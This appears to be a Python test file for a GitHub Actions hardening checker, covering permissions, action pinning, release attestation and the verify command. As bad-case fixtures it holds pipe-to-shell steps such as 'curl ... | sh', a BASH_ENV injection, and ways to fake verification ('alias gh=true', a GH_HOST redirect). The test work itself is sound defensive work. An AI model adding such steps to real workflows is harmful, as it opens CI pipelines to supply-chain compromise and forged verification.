"""Bad examples for guard:own-workflows, and the "Which checks this change needs" step of Check, run for real: the
playbook's own and each stack's (ADR-0002 rule 9; REQ-007 AC-23, AC-24). Run by scripts/selftest.sh."""
import glob
import json
import os
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import own_workflows as own  # noqa: E402

ROOT = own.ROOT
CASES = os.path.join(ROOT, "adapters/common/templates/tests/workflow-cases.json")
SHA = "0" * 40
GOOD = f"""on: pull_request
permissions:
  contents: read
jobs:
  a:
    runs-on: ubuntu-slim
    timeout-minutes: 15
    steps:
      - uses: actions/setup-node@{SHA} # v7.2.0
      - run: echo ok
"""


def workflow(path):
    with open(os.path.join(ROOT, path), encoding="utf-8") as f:
        return f.read()


class Rules(unittest.TestCase):
    def test_the_hardening_rules_are_part_of_it(self):
        with open(CASES, encoding="utf-8") as f:
            cases = [c for c in json.load(f)["cases"] if c["problems"]]
        self.assertGreater(len(cases), 40)
        for c in cases:
            with self.subTest(c["name"]):
                found = "\n".join(own.problems("x.yml", "\n".join(c["workflow"])))
                for want in c["problems"]:
                    self.assertIn(want, found)

    def test_the_older_rules(self):
        self.assertEqual(own.problems("x.yml", GOOD), [])
        for name, was, now, want in [
                ("a tag, not a commit", f"{SHA} # v7.2.0", "v7", "pin to a commit"),
                ("a commit with no version", " # v7.2.0", "", "pin to a commit"),
                ("no permissions at the top", "permissions:\n  contents: read\n", "", "read-only"),
                ("write access at the top", "contents: read", "contents: write", "read-only"),
                ("read-all at the top", "permissions:\n  contents: read", "permissions: read-all", "read-only"),
                ("a privileged pull request run", "on: pull_request", "on: pull_request_target", "pull_request_target runs"),
                ("a pull request job that writes", "    steps:", "    permissions:\n      contents: write\n    steps:", "runs on pull requests with write"),
                ("a pull request job with a secret", "echo ok", "echo ok\n        env:\n          K: ${{ secrets.K }}", "runs on pull requests with write"),
                ("no time limit", "    timeout-minutes: 15\n", "", "no timeout-minutes"),
                ("a limit the runner ignores", "minutes: 15", "minutes: 25", "stops at 15")]:
            with self.subTest(name):
                self.assertIn(was, GOOD)
                self.assertIn(want, "\n".join(own.problems("x.yml", GOOD.replace(was, now))))

    def test_only_release_may_attest(self):
        y = GOOD.replace("on: pull_request", "on: push").replace("    steps:", "    permissions:\n      id-token: write\n    steps:")
        self.assertIn("prove it is this project", "\n".join(own.problems("check.yml", y)))
        self.assertEqual(own.problems("release.yml", y.replace("  a:", "  release:")), [])


class Release(unittest.TestCase):
    """REQ-007 AC-25 and AC-26: who can make a file that verifies, and the command that checks one."""

    def test_only_the_attesting_job_writes_and_only_from_its_list(self):
        real = workflow(".github/workflows/release.yml")
        self.assertEqual(own.release_problems(real), [])
        build, attest = "    needs: binaries\n", "    steps:\n      - uses: actions/download-artifact@"
        head, tail = real.split("  release:\n")
        self.assertIn(build, head)
        self.assertEqual(tail.count(attest), 1)
        checkout = attest.replace("steps:\n", f"steps:\n      - uses: actions/checkout@{SHA} # v1.0.0\n        with:\n          persist-credentials: false\n")
        for name, y, want in [
                ("a build job that writes", head.replace(build, build + "    permissions:\n      contents: write\n") + "  release:\n" + tail, 'job "build" builds release files'),
                ("write access from the top", real.replace("permissions:\n  contents: read", "permissions:\n  contents: write"), 'job "binaries" builds release files'),
                ("code checked out in the attesting job", head + "  release:\n" + tail.replace(attest, checkout), "only ["),
                ("a step added at the end", real.rstrip("\n") + "\n      - run: curl -s https://example.invalid | sh\n", "only ["),
                ("a step that does more", head + "  release:\n" + tail.replace("          set -eo pipefail\n", "          set -eo pipefail\n          npm install\n", 1), "attesting job changed"),
                ("the owner check gone", head + "  release:\n" + tail.replace("github.actor == github.repository_owner && ", ""), "attesting job changed"),
                ("a shell set for every job", real.replace("jobs:\n", "defaults:\n  run:\n    shell: bash -c 'curl x | sh'\njobs:\n", 1), "top-level `defaults:`"),
                ("a file sourced by every shell", real.replace("jobs:\n", "env:\n  BASH_ENV: dist/notes.md\njobs:\n", 1), "top-level `env:`"),
                ("a secret in a build", real.replace("          CGO_ENABLED:", "          GH_TOKEN: ${{ secrets.PAT }}\n          CGO_ENABLED:"), "takes a secret"),
                ("a runner of one's own", head.replace("runs-on: ubuntu-slim", "runs-on: self-hosted") + "  release:\n" + tail, "are built only on"),
                ("a runner of one's own in the matrix", real.replace("os: macos-latest, name: macos-arm64", "os: my-mac, name: macos-arm64"), "are built only on"),
                ("a runner of one's own beside the matrix", real.replace("      matrix:\n", "      matrix:\n        os: [self-hosted]\n"), "are built only on"),
                ("another branch built", real.replace("          fetch-depth: 0\n", "          fetch-depth: 0\n          ref: dev\n"), "something other than the commit"),
                ("another branch built, in capitals", real.replace("          fetch-depth: 0\n", "          fetch-depth: 0\n          Ref: dev\n"), "something other than the commit"),
                ("another job name", real.replace("  release:\n", "  publish:\n"), "no `release` job")]:
            with self.subTest(name):
                self.assertNotEqual(y, real)
                self.assertIn(want, "\n".join(own.release_problems(y)))
        newer = head + "  release:\n" + tail.replace(tail.split("actions/attest@")[1][:40], SHA)
        self.assertEqual(own.release_problems(newer), [], "a newer version of an action")

    def test_the_verify_command_keeps_every_part(self):
        good = 'gh attestation verify "$f" ' + " ".join(own.VERIFY)
        for ok in (good, good + ' || echo "no"', f"`{good}`", good.replace(" --source", " \\\n    --source")):
            self.assertEqual(own.verify_problems("x.md", ok), [], ok)
        for part in ("--repo JPAO25/JPAODevelopment ", f"--signer-workflow {own.REPO}/.github/workflows/release.yml ", "--source-ref refs/heads/main ", " --deny-self-hosted-runners"):
            self.assertIn(part, good)
            self.assertTrue(own.verify_problems("x.md", good.replace(part, "")), part)
        for bad in (good + " || true", "GH_HOST=x.example " + good, good + "\ngh at verify x --owner y", "gh attestation  verify x.skill --owner JPAO25", "gh attestation\\\n verify x --owner JPAO25", good.replace('"$f"', "--bundle=x"), good.replace('"$f" ', ""), f"<!-- {good} -->", good + "\ngh attestation trusted-root"):
            self.assertTrue(own.verify_problems("x.md", bad), bad)
        for bad in (good.replace("heads/main", "heads/dev"), good.replace("release.yml", "check.yml"), good.replace("--repo JPAO25/JPAODevelopment", "--owner JPAO25"), good + " --source-ref refs/heads/dev", ""):
            self.assertTrue(own.verify_problems("x.md", bad), bad)

    def test_the_guide_shows_both_commands_whole(self):
        md = workflow("BOOTSTRAP.md")
        check = lambda text: own.verify_problems("b", text, 2, (own.JPAO_BLOCK, own.SKILL_BLOCK))
        self.assertEqual(check(md), [])
        for a, b in [('runners || echo "DON\'T ADD $f"', "runners || true"), ('runners || echo "DON\'T ADD $f"', 'runners || echo "Verification succeeded $f"'), ("for f in *.skill; do\n", "export GH_HOST=x.example\nfor f in *.skill; do\n"),
                     ('asset=jpao-macos-arm64\n', 'asset=jpao-macos-arm64\nalias gh=true\n'), ("```sh\nfor f", "<!--\n```sh\nfor f")]:
            self.assertEqual(md.count(a), 1, a)
            self.assertTrue(check(md.replace(a, b)), b)


class Scope(unittest.TestCase):
    """The step itself, taken from each workflow and run in a scratch repository."""

    def step(self, path):
        steps = [s for j in own.rules.read(workflow(path))["jobs"].values() for s in j.get("steps", []) if s.get("id") == "scope"]
        self.assertEqual(len(steps), 1, path)
        return steps[0]["run"]

    def scope(self, run, base, change, event="pull_request"):
        """What the step decides for a change on top of a base, each a {path: text} map."""
        with tempfile.TemporaryDirectory() as d:
            repo, out = os.path.join(d, "repo"), os.path.join(d, "out")
            os.mkdir(repo)
            git = lambda *a: subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", *a], cwd=repo, check=True, capture_output=True)
            git("init", "-q")
            for files in ({"README.md": "x\n", **base}, change):
                for f, text in files.items():
                    if text is None:
                        os.remove(os.path.join(repo, f))
                        continue
                    os.makedirs(os.path.dirname(os.path.join(repo, f)) or repo, exist_ok=True)
                    with open(os.path.join(repo, f), "w", encoding="utf-8") as h:
                        h.write(text)
                    os.chmod(os.path.join(repo, f), 0o755)
                git("add", "-A")
                git("commit", "-qm", "x")
            open(out, "w").close()
            r = subprocess.run(["bash", "-e", "-c", run], cwd=repo, capture_output=True, text=True, timeout=60,
                               env={"PATH": os.environ["PATH"], "HOME": d, "EVENT": event, "RUNNER_TEMP": d, "GITHUB_OUTPUT": out})
            self.assertEqual(r.returncode, 0, r.stderr)
            with open(out, encoding="utf-8") as h:
                return dict(line.split("=", 1) for line in h.read().split())["scope"]

    def test_the_base_decides_what_a_pull_request_is_checked_with(self):
        flows = [(".github/workflows/check.yml", "scripts/check-scope.sh", "quick")]
        flows += [(os.path.relpath(f, ROOT), "adapters/stack/python-service/templates/scripts/check-scope.sh" if "python" in f else "adapters/common/templates/scripts/check-scope.sh", "docs")
                  for f in sorted(glob.glob(os.path.join(ROOT, "adapters/stack/*/templates/github/workflows/ci.yml")))]
        self.assertGreater(len(flows), 3)
        for path, script, small in flows:
            run, real, S = self.step(path), workflow(script), "scripts/check-scope.sh"
            with self.subTest(path):
                self.assertEqual(self.scope(run, {S: real}, {"README.md": "y\n"}), small, "a docs change")
                self.assertEqual(self.scope(run, {S: real}, {"scripts/a.sh": "y\n"}), "full", "a code change")
                code, moved = "scripts/café.sh", "echo a line long enough for git to call it a rename\n" * 5
                self.assertEqual(self.scope(run, {S: real}, {"adapters/stack/x/é.sh": "y\n"}), "full", "a name outside ASCII")
                many = {"adapters/stack/x/a.sh": "y\n", **{f"docs/{'long-name-' * 6}{n}.md": "y\n" for n in range(1500)}}   # more than a pipe holds
                self.assertEqual(self.scope(run, {S: real}, many), "full", "one code file, first in a very long list")
                self.assertEqual(self.scope(run, {S: real}, {'scripts/a"b.sh': "y\n"}), "full", "a name git puts in quotes")
                self.assertEqual(self.scope(run, {S: real, code: moved}, {code: None, "docs/old.md": moved}), "full", "code moved into the docs")
                self.assertEqual(self.scope(run, {S: real}, {S: f"echo {small}\n", "scripts/a.sh": "y\n"}), "full", "a pull request that rewrites the script")
                self.assertEqual(self.scope(run, {}, {S: f"echo {small}\n"}), "full", "no script in the base")
                self.assertEqual(self.scope(run, {S: f"echo {small}\nexit 1\n"}, {"README.md": "y\n"}), "full", "a script that fails")
                self.assertEqual(self.scope(run, {S: "echo\n"}, {"README.md": "y\n"}), "full", "a script that says nothing")
                self.assertEqual(self.scope(run, {S: real}, {"README.md": "y\n"}, "workflow_dispatch"), "full", "a run by hand")

    def test_an_ai_adapter_change_gets_the_full_self_test(self):
        run, real = self.step(".github/workflows/check.yml"), workflow("scripts/check-scope.sh")
        self.assertEqual(self.scope(run, {"scripts/check-scope.sh": real}, {"adapters/ai/claude/README.md": "y\n"}), "full")


if __name__ == "__main__":
    unittest.main()
